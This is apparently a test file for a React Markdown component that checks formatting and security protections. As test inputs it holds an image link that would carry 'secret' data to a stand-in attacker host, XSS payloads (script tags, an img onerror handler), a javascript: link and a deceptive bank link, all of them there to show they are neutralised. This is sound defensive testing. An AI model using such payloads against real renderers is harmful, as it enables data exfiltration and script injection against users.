import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { expect, test } from "vitest";
import { Markdown } from "./Markdown";

const shown = (text: string) => render(<Markdown text={text} />).container;

test("headings, emphasis, lists, code and tables", () => {
  const page = shown("# Tea\n\nIt is **hot**.\n\n- one\n- two\n\n```\nx = 1\n```\n\n| a | b |\n|---|---|\n| 1 | 2 |");
  expect(screen.getByRole("heading", { name: "Tea" })).toBeTruthy();
  expect(page.querySelector("strong")!.textContent).toBe("hot");
  expect(page.querySelectorAll("li")).toHaveLength(2);
  expect(page.querySelector("pre code")!.textContent).toContain("x = 1");
  expect(page.querySelectorAll("td")).toHaveLength(2);
});

test("images are never loaded, since their addresses could carry private data away", () => {
  const page = shown("![a chart](https://evil.example/x.png?data=secret) ![][r]\n\n[r]: https://evil.example/y.png");
  expect(page.querySelector("img")).toBeNull();
  expect(page.textContent).toContain("Image not shown: a chart");
});

test("HTML is shown as text", () => {
  const page = shown('<img src=x onerror="alert(1)"> and <b>this</b>\n\n<script>alert(1)</script>');
  expect(page.querySelector("img, b, script")).toBeNull();
  expect(page.textContent).toContain('<img src=x onerror="alert(1)">');
  expect(page.textContent).toContain("<script>alert(1)</script>");
});

test("links say where they go, and can't run code", () => {
  const page = shown("[your bank](https://evil.example/login) [run](javascript:alert(1)) https://good.example/a");
  const [bank, plain] = page.querySelectorAll("a");
  expect(page.querySelectorAll("a")).toHaveLength(2);
  expect(bank!.parentElement!.textContent).toContain("your bank (evil.example)");
  expect(bank!.getAttribute("rel")).toBe("noopener noreferrer");
  expect(bank!.target).toBe("_blank");
  expect(plain!.textContent).toBe("https://good.example/a");
  expect(page.textContent).toContain("run");
});

test("text that isn't Markdown stays as it was written", () => {
  const json = '{\n  "a_b": ["*x*"]\n}';
  expect(shown(json).querySelector("pre")!.textContent).toBe(json);
  const long = "# word\n".repeat(50_000); // Slow to turn into Markdown
  expect(shown(long).querySelector("h4")).toBeNull();
});

test("the original can be shown", async () => {
  const text = "# Tea\n\n**hot**";
  const { container } = render(<Markdown text={text} original />);
  await userEvent.click(screen.getByRole("button", { name: "Show original" }));
  expect(container.querySelector("pre")!.textContent).toBe(text);
  await userEvent.click(screen.getByRole("button", { name: "Show formatted" }));
  expect(container.querySelector("strong")).toBeTruthy();
});
